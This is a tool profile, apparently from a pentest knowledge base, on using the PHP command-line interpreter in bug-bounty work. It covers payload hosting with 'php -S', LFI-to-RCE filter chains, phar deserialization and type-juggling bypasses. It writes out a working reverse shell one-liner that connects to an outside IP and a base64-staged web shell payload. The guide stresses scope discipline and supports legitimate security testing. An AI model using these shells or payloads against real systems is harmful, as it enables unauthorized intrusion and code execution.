---
name: "php"
categories:
  - web
version: "8.5.12-3"
homepage: "https://www.php.net/"
origin: "arch"
arch-repo: "extra"
packaged-by: [arch, kali, nixpkgs]
arch-builddate: "2026-11-02"
build-system: autotools
license: PHP-3.01
meta-checked: "2026-11-09"
github-repo: "php/php-src"
github-stars: 41770
github-pushed: "2026-11-09"
github-archived: false
github-issues: 2321
github-match: "exact"
gh-checked: "2026-11-09"
worth: 9.1
worth-basis: "full (activity+popularity+recency+adoption)"
worth-checked: "2026-11-09"
github-commits-year: 6443
gh-activity-checked: "2026-11-09"
last-refresh: "2026-12-03"
---

# php

> General-purpose scripting language whose CLI binary doubles as an offensive workhorse: instant web server, code-execution one-liners, and the runtime for exploit scripts and .phar tools.

*Corpus-grounded (built-in web server hosting, `-r` one-liners, helper-script and phar execution patterns); flags verified against the PHP manual's command-line options reference.*

## What it's for

This is the PHP interpreter itself, not a security tool. In practice it earns a place in a pentest toolkit in three ways: `php -S` stands up a working HTTP server in any directory in one command (payload hosting, serving a cloned site, catching exfil over HTTP); `php -r` executes arbitrary PHP without writing a file, which covers quick base64/hex decoding, hashing, file inspection and reverse shells on hosts that ship PHP; and the plain `php script.php` form runs the many single-file exploit helpers, key generators and .phar-packaged utilities that circulate as PHP source. It does nothing offensive by itself — the value is that the binary is present nearly everywhere PHP apps run, including on compromised targets. `php -v`, `php -m` and `php --ini` are the quick triage commands for version, loaded extensions and configuration paths.

## Typical use cases

### Stand up an instant web server to serve payloads

```
php -S 0.0.0.0:8000 -t /srv/payloads
```

Outcome: the built-in development server starts and serves `/srv/payloads` over HTTP on port 8000 (banner: `PHP x.y.z Development Server started`); any file dropped in the docroot becomes downloadable from the target. Omit `-t` to serve the current directory, and bind `127.0.0.1:port` instead when the server should only be reachable through a tunnel. A PHP file name placed after the address (e.g. `php -S 0.0.0.0:8000 index.php`) is used as a router script that every request passes through.

### Fire a reverse shell one-liner on a PHP host

```
php -r '$sock=fsockopen("198.51.100.10",443);exec("/bin/sh -i <&3 >&3 2>&3");'
```

Outcome: connects back to the listener on 198.51.100.10:443 and pipes an interactive `/bin/sh` over the socket; start the matching `nc -lvnp 443` first. Works when a command-execution path exists but writing a file to disk is undesirable.

### Decode or inspect data with a one-liner

```
php -r 'print(file_get_contents("php://filter/convert.base64-decode/resource=encoded.txt"));'
```

Outcome: decodes the base64 body of `encoded.txt` and prints it, without creating temp files. Any PHP stream wrapper is fair game here — the same pattern reads `data://`, `expect://` or chained `php://filter/...` resources, and functions like `print_r(getimagesize($f))` quickly verify what a suspect uploaded file really is.

### Run a local exploit-helper script

```
php -f generate.php > merge.log
```

Outcome: executes the PHP script in the current directory (`-f` is optional — plain `php generate.php` is equivalent) and, here, captures its output in `merge.log`. Single-file helpers for key generation, decryption or payload serialization are typically run exactly this way, often feeding their output straight into another command with a pipe.

### Run a .phar-packaged tool

```
php magescan.phar scan:all http://target.example.com
```

Outcome: executes the PHP archive as a program with its own subcommands, same as any scanner CLI. Many PHP security tools ship as a single `.phar` file, so the interpreter is the only dependency needed to run them.

### Build a phar archive with phar.readonly disabled

```
php -d phar.readonly=0 build_phar.php
```

Outcome: runs the archive-building script with the INI entry `phar.readonly` set to `0` for this process only, allowing `new Phar(...)`/`Phar::buildFromDirectory()` to write the archive. Without `-d` (or the long `--define`) the creation step fails, since `phar.readonly` defaults to on.

### Drop into the interactive shell

```
php -a
```

Outcome: starts an interactive REPL (`php >` prompt) where snippets can be tested line by line before being folded into a one-liner or script; `exit` leaves. Useful for working out exact serialization/encryption behavior against the local interpreter before running it against a target.

## Bug bounty workflow with php

The single most important fact about `php` on an authorized program: **almost everything you do with the local `php` binary is offline.** Building a `php://filter` chain, crafting a serialized gadget, assembling a `.phar`, hosting a payload with `php -S`, testing a one-liner in `php -a` — none of it touches the target. The target sees exactly one thing: the **single crafted request** you eventually fire at the live app. That request is the discipline boundary. Everything before it is local tool-building you can iterate on freely; the moment the payload leaves for the scope, program rate/scope rules apply, and one well-aimed request is almost always enough.

This flips the usual recon posture. `php` is not here to enumerate the attack surface — it is the local workbench where you *weaponise and pre-validate* the PHP-specific bug classes a PHP target exposes (LFI→RCE via filter chains, object injection / `.phar` deserialization, type-juggling auth bypass, SSRF via stream wrappers), so that the request you send is correct on the first try instead of a noisy scanner spray.

### Phase 0 — Fingerprint the target's PHP, then mirror it locally

PHP exploitation is version- and extension-sensitive: a gadget chain that works on 7.4 breaks on 8.x; a filter chain needs `iconv`; type-juggling (`==`) behaviour and `0e...` magic-hash comparisons changed meaningfully across 8.0+. Before building anything, learn what the target runs (`Server`/`X-Powered-By` headers, version-specific error text, `phpinfo` if exposed), then interrogate your *local* interpreter so the two match:

```bash
php -v                 # local version — line up with the target's major.minor
php -m                 # compiled-in modules: confirm iconv, phar, openssl, curl present
php --ini              # which php.ini is loaded (affects phar.readonly, allow_url_*)
php --ri phar          # per-extension config, e.g. phar.readonly state
```

If the target runs an older line than you have installed, pin a matching PHP (container or a side-by-side build) before trusting any serialized-gadget PoC — a false negative here wastes a real finding.

### Phase 1 — Build and validate exploitation primitives locally (zero target traffic)

Construct the payload offline and prove it against your own interpreter first. Lint and dry-run everything:

```bash
php -l exploit.php                         # syntax-check only (lint), never executes
php -r 'echo base64_encode("<?php system($_GET[0]); ?>");'   # stage a payload
php -a                                     # REPL: test gadget/serialize/encrypt behaviour
```

For LFI→RCE, generate the `php://filter` chain with a dedicated generator and *verify it reproduces your payload locally* before sending it anywhere:

```bash
# confirm a generated filter chain decodes back to the intended PHP, locally:
php -r 'print(file_get_contents("php://filter/convert.base64-decode/resource=chain.txt"));'
```

For object-injection / phar work, build the archive locally (phar creation needs the INI flag flipped for this process only):

```bash
php -d phar.readonly=0 build_phar.php      # emits the .phar you will later deliver
```

### Phase 2 — Stage and host, scoped to infrastructure you control

When a chain needs an attacker-hosted component (a remote `.phar`, a polyglot upload, an exfil sink, an XXE/SSRF callback), `php -S` stands one up instantly — but bind it deliberately:

```bash
php -S 127.0.0.1:8000 -t ./payloads       # reachable only through YOUR tunnel
```

Bind `127.0.0.1` (or a VPN/interface you own) and reach it over an SSH/ngrok tunnel; `0.0.0.0` exposes your payload directory to the whole network. The listener and the hosted files are *your* infrastructure — in scope by definition — so this phase still sends nothing to the target.

### Phase 3 — Triage which PHP bug classes the target actually exposes

Map the observed app behaviour to the primitive that reaches it, so you fire the right single request:

- **Unsanitised `include`/`require` with user input** → `php://filter` chain → RCE (the most reliable LFI→RCE in modern PHP; needs `iconv`).
- **`unserialize()` on user data, or a sink reachable via `phar://`** → object injection; a `.phar` metadata payload triggers on any filesystem op (`file_exists`, `getimagesize`, …) against a `phar://` path.
- **Loose comparison on secrets/tokens (`==`, `in_array` without strict)** → type-juggling / magic-hash bypass; rehearse the exact comparison in `php -a` first.
- **Stream-wrapper-reachable fetch** → SSRF / file read via `data://`, `expect://`, `php://filter`, `http://` (gated by `allow_url_include`/`allow_url_fopen`).

### Phase 4 — First contact: fire the one crafted request

This is the only step that touches the scope. Send the single validated payload, capture the full request/response, and stop:

```bash
curl -sS --form-string 'page=php://filter/convert.iconv.UTF8.CSISO2022KR|...|convert.base64-decode/resource=index' \
     'https://app.example.com/?page=' -i
```

One request proves the vulnerability. Resist the reflex to loop or fuzz variants against the live host — if the first correct payload fails, go back to Phase 1 and fix it locally, not by hammering the target.

### Phase 5 — Targeted active testing on the scoped subset

If confirmation needs a few more requests (e.g. walking a filter chain to exfiltrate a config file, or an error-based oracle), keep them minimal, rate-limited, and confined to the exact in-scope endpoint. Drive the loop from PHP's own line-processing mode when you need one controlled request per input line:

```bash
# one request per candidate path, your own pacing — not a scanner fan-out
seq 1 50 | php -R 'usleep(200000); echo trim(shell_exec("curl -s ...".$argn));'
```

Prefer a hand-built, auditable loop over pointing a generic scanner at a PHP endpoint: you know exactly how many requests left your box and where they went.

### Phase 6 — Diff behaviour across PHP versions

PHP's own release history is a time series, and exploit viability moves with it. When a PoC half-works, reproduce it under two local interpreter versions and diff the behaviour — this is how you explain *why* a gadget fires on the target but not your first local test, and how you predict what a program's upcoming PHP upgrade will break or newly expose:

```bash
php8.1 -r '<gadget test>' ; echo "---" ; php8.3 -r '<gadget test>'   # compare outputs
```

Divergence (a changed serialization format, a removed function, a tightened comparison) is the signal: match your delivered payload to the target's actual version, and note version-gated findings explicitly in the report.

## Where the money is with php

`php`'s job is to be the local runtime that turns a suspected PHP weakness into a reliable, one-shot payload; the payouts come from the bug classes it lets you reach cleanly. Priorities, with the `php` feature that reaches each and the realistic dupe risk:

| Priority | Finding class | `php` feature that reaches it | Typical severity | Dupe risk |
|---|---|---|---|---|
| 1 | LFI → RCE via `php://filter` chain | local chain gen + `php://filter` decode validation | Critical | Medium — common technique, but correct chains still miss |
| 2 | Object injection / `.phar` deserialization → RCE | `php -d phar.readonly=0` build; local gadget test in `php -a` | Critical | Low–Medium — gadget crafting is manual, few automate it |
| 3 | SSRF / file read via stream wrappers (`data://`, `expect://`, `php://filter`) | `php -r` to pre-build wrapper payloads | High | Medium |
| 4 | Type-juggling / magic-hash auth bypass | `php -a` to reproduce the exact loose comparison | High | Medium |
| 5 | Unrestricted file upload → RCE (polyglot / `.phar` / `.phtml`) | `php -S` to host, local build of the artefact | Critical | Medium |
| 6 | Deserialization in a `.phar`-reachable sink (no obvious `unserialize`) | local `.phar` metadata crafting | High–Critical | Low — the long tail others skip |
| 7 | Config/source exfiltration via filter chains | filter-chain validation locally before one live pull | Medium–High | Medium |

The best risk/reward rows are #2 and #6: phar/object-injection findings reward a correctly-built gadget chain that generic scanners never produce, so dupe risk is low — but they demand exactly the local, version-matched validation that the `php` binary makes cheap. #1 is the highest-volume class; your edge there is a *working* chain with live proof, not a scanner's "possible LFI" flag.

## Command recipes

Each block pairs a command with what you should see. Flag spellings are verified against the PHP manual's command-line options reference and the Arch `php.1` man page (PHP 8.5).

```bash
# Version + extension triage (do this before trusting any PoC)
php -v && php -m | grep -iE 'iconv|phar|openssl|curl|mbstring'
#   -> interpreter version line, then the modules exploitation chains depend on.
#      Missing iconv => filter-chain RCE won't build; missing phar => no .phar gadget.
```

```bash
# Syntax-check an exploit script without executing it
php -l exploit.php
#   -> "No syntax errors detected in exploit.php" (or the parse error + line).
#      -l / --syntax-check lints only; it never runs the file. Safe on untrusted .php.
```

```bash
# Run code without a file; stage/transform a payload
php -r 'echo base64_encode(file_get_contents("shell.php"));'
#   -> base64 of the payload on stdout. -r / --run takes PHP without <?php ?> tags.
```

```bash
# Define an INI entry for one process (enable phar writing)
php -d phar.readonly=0 build_phar.php
#   -> runs the builder with phar.readonly off ONLY for this invocation.
#      -d foo=bar / --define sets one INI entry; the system php.ini is untouched.
```

```bash
# Built-in web server to host attacker-controlled payloads, bound to localhost
php -S 127.0.0.1:8000 -t ./payloads
#   -> "PHP x.y.z Development Server (http://127.0.0.1:8000) started".
#      -S addr:port starts it; -t sets docroot. Bind 127.0.0.1 and tunnel in —
#      0.0.0.0 publishes your payloads to the whole network. Dev server only.
```

```bash
# Router script: inspect/log every request the hosted server receives
php -S 127.0.0.1:8000 router.php
#   -> a trailing .php file is a ROUTER run at the start of each request; if it
#      returns false the requested resource is served as-is. Good for a logging/
#      canary sink that records exfil callbacks.
```

```bash
# Interactive REPL to rehearse a gadget / comparison before firing it
php -a
#   -> "Interactive shell" and a `php >` prompt. Test unserialize(), loose-compare
#      (==) and magic-hash behaviour against the exact local version. exit to leave.
```

```bash
# One controlled request per input line (auditable, self-paced loop)
seq 1 20 | php -B 'echo "start\n";' -R 'usleep(300000); echo $argn.PHP_EOL;' -E 'echo "done\n";'
#   -> -R runs code per stdin line ($argn = line, $argi = line number);
#      -B runs once before, -E once after. Build a rate-limited probe loop whose
#      request count you control exactly, instead of a scanner fan-out.
```

```bash
# Reflect on a function/class/extension (offline API checks)
php --rf unserialize     # function signature/info  (--ri <ext>, --rc <class>, --re <ext>)
#   -> --rf/--rfunction prints the function's reflection info. Useful to confirm
#      signatures and available classes when crafting gadget chains locally.
```

```bash
# Decode/inspect data through stream wrappers, no temp files
php -r 'print(file_get_contents("php://filter/convert.base64-decode/resource=blob.txt"));'
#   -> prints the decoded content. Validates locally that a filter chain you plan
#      to send actually reconstructs the intended payload.
```

## Pitfalls, noise and scope discipline

`php` rarely gets a hunter banned on its own — the local workbench sends nothing — but misuse turns a clean one-shot into noise or a scope breach, and the interpreter itself is a liability when you run other people's exploit code.

- **Exposing `php -S` on `0.0.0.0`.** The dev server has no auth and serves your whole payload directory; bound to `0.0.0.0` on a shared or public network it hands your tooling (and any exfil it has caught) to anyone. Bind `127.0.0.1` and tunnel. The manual is explicit that the built-in server is for development only and must not be used on a public network.
- **Spraying the live target instead of iterating locally.** The whole point of `php` here is that you perfect the payload offline and spend *one* request on the scope. Looping curl/fuzzing payload variants against the live app is the self-own — it trips WAFs and burns the program's rate budget to do badly what a local REPL does for free. If the first correct payload fails, fix it in `php -a`, don't hammer the host.
- **Version mismatch → false negatives.** Testing a 7.x gadget on your 8.5 interpreter (or vice-versa) can "disprove" a real bug. Match the target's major.minor (Phase 0) before concluding a chain doesn't work.
- **Running untrusted exploit `.php` unsandboxed.** PHP loads code relative to the script's and the current directory; a downloaded "PoC" can do anything the moment you run it. Keep downloaded exploits in their own directory, read them first, lint with `php -l`, and run them in a throwaway container — never from a directory holding your creds or notes.
- **Leaving listeners and caught data lying around.** An OOB `php -S` sink may capture tokens or internal data from the target. Treat that like any sensitive capture: hold it only as long as the PoC needs, keep it on infrastructure you control, and don't pipe it through third-party services.
- **`phar.readonly` and deprecations.** Phar creation fails silently-ish without `-d phar.readonly=0`; and functions used in old PoCs may be removed in 8.x. Confirm with `php -l` / a quick `php -r` before blaming the target.
- **Scope of your infrastructure.** The payload host, tunnel, and callback listener must be yours and clearly out-of-band; only the crafted request may reach the program's scope. State that boundary in the report.

## Reporting evidence

`php` is an exploitation enabler, so the report is the validated finding it produced, not "php output". Give the triager a path from local build to live proof:

- **Target PHP fingerprint:** the version/extensions you inferred and how (headers, error text, `phpinfo`), since the finding is often version-gated.
- **The exact crafted request and full response** from Phase 4 — the single live request/response pair that proves the vuln, with status, relevant headers, and a minimal redacted body showing execution/read.
- **Local reproduction steps:** the generator/command used to build the payload (filter-chain generator invocation, `php -d phar.readonly=0 build_phar.php`, the `php -a` snippet for a type-juggling comparison) so the triager can rebuild it deterministically.
- **Minimal PoC, not a shell:** prove code execution or file read with the least-impactful command (`id`, read one in-scope config path). Do not pivot, exfiltrate at scale, or persist.
- **Scope statement:** note that all payload construction and hosting ran on infrastructure you control and generated no target traffic, and that live testing was a single (or minimal, rate-limited) request to the in-scope endpoint.

## References

- PHP manual — command-line options reference — https://www.php.net/manual/en/features.commandline.options.php
- PHP manual — built-in web server (`-S`, `-t`, router) — https://www.php.net/manual/en/features.commandline.webserver.php
- Arch Linux `php.1` man page — full CLI flag list (PHP 8.5) — https://man.archlinux.org/man/extra/php/php.1.en
- PHP manual — `php://` stream wrappers / filters — https://www.php.net/manual/en/wrappers.php.php
- PHP manual — Phar archives and `phar.readonly` — https://www.php.net/manual/en/phar.configuration.php
- PHP RFC — limit maximum number of filter chains (LFI→RCE context, links Synacktiv/ambionics tooling) — https://wiki.php.net/rfc/limit-maximum-number-of-filter-chains
- Synacktiv `php_filter_chain_generator` — filter-chain → payload generator — https://github.com/synacktiv/php_filter_chain_generator
- ambionics `wrapwrap` — prefix/suffix filter-chain generator — https://github.com/ambionics/wrapwrap
- PayloadsAllTheThings — File Inclusion (LFI→RCE, filter chains, phar) — https://swisskyrepo.github.io/PayloadsAllTheThings/File%20Inclusion/

*Research supplement added 2026-12-03, grounded in the PHP manual (command-line options, built-in web server, stream wrappers, Phar configuration), the Arch `php.1` man page for PHP 8.5, and the PHP filter-chain RFC (model: claude-opus-4-8).*
